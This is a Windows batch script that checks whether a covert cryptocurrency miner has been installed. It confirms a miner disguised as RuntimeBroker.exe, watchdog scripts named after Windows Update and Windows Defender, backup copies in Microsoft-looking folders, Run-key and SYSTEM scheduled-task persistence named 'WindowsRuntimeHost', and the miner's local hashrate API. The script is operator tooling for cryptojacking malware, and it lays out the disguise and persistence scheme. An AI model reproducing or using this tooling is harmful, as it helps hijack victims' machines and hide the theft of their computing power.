@echo off
chcp 65001 >nul
title Check
set "DEST=%LOCALAPPDATA%\Microsoft\Windows\Runtime"
set "BACKUP=%PROGRAMDATA%\Microsoft\Windows\Runtime"
set "BACKUP2=%LOCALAPPDATA%\Microsoft\Windows\WinSxS"

cls
echo.
echo ============================================
echo   CHECK INSTALL
echo ============================================
echo.

echo [1] DIRS
if exist "%DEST%" (echo   OK   DEST) else (echo   MISS DEST)
if exist "%BACKUP%" (echo   OK   BACKUP) else (echo   MISS BACKUP)
if exist "%BACKUP2%" (echo   OK   BACKUP2) else (echo   MISS BACKUP2)
echo.

echo [2] FILES in DEST
if exist "%DEST%\RuntimeBroker.exe" (echo   OK   miner) else (echo   MISS miner)
if exist "%DEST%\svc.vbs" (echo   OK   svc.vbs) else (echo   MISS svc.vbs)
if exist "%DEST%\WindowsUpdate.vbs" (echo   OK   WD1) else (echo   MISS WD1)
if exist "%DEST%\WindowsDefender.vbs" (echo   OK   WD2) else (echo   MISS WD2)
echo.

echo [3] FILES in BACKUP
if exist "%BACKUP%\RuntimeBroker.exe" (echo   OK   miner) else (echo   MISS miner)
if exist "%BACKUP%\WindowsDefender.vbs" (echo   OK   WD2) else (echo   MISS WD2)
echo.

echo [4] FILES in BACKUP2
if exist "%BACKUP2%\RuntimeBroker.exe" (echo   OK   miner) else (echo   MISS miner)
if exist "%BACKUP2%\WindowsDefender.vbs" (echo   OK   WD2) else (echo   MISS WD2)
echo.

echo [5] MINER SIZE (must be ^> 1 MB)
if exist "%DEST%\RuntimeBroker.exe" (
    for %%F in ("%DEST%\RuntimeBroker.exe") do echo   DEST: %%~zF bytes
) else (
    echo   miner NOT FOUND in DEST
)
echo.

echo [6] PROCESSES
tasklist /FI "IMAGENAME eq RuntimeBroker.exe" 2>nul | find /I "RuntimeBroker" >nul
if errorlevel 1 (
    echo   No RuntimeBroker.exe in tasklist
) else (
    echo   RuntimeBroker.exe PRESENT
    powershell -NoProfile -Command "Get-CimInstance Win32_Process -Filter \"Name='RuntimeBroker.exe'\" | Select-Object ProcessId,ExecutablePath | Format-Table -AutoSize" 2>nul
)
echo.

echo [7] WSCRIPT PROCESSES
tasklist /FI "IMAGENAME eq wscript.exe" 2>nul | find /I "wscript" >nul
if errorlevel 1 (
    echo   No wscript.exe
) else (
    echo   wscript.exe PRESENT
)
echo.

echo [8] AUTOSTART
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsRuntimeHost" >nul 2>&1
if errorlevel 1 (echo   MISS HKCU) else (echo   OK   HKCU)
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsRuntimeHost" >nul 2>&1
if errorlevel 1 (echo   MISS HKLM) else (echo   OK   HKLM)
schtasks /Query /TN "WindowsRuntimeHost" >nul 2>&1
if errorlevel 1 (echo   MISS SYSTEM task) else (echo   OK   SYSTEM task)
echo.

echo [9] API
powershell -NoProfile -Command "try { $r = Invoke-RestMethod 'http://127.0.0.1:14666/2/summary' -TimeoutSec 5 -EA Stop; Write-Host ('   hashrate: ' + $r.hashrate.total[0] + ' H/s') } catch { Write-Host '   API NOT RESPONDING' }" 2>nul
echo.

echo ============================================
echo   END
echo ============================================
pause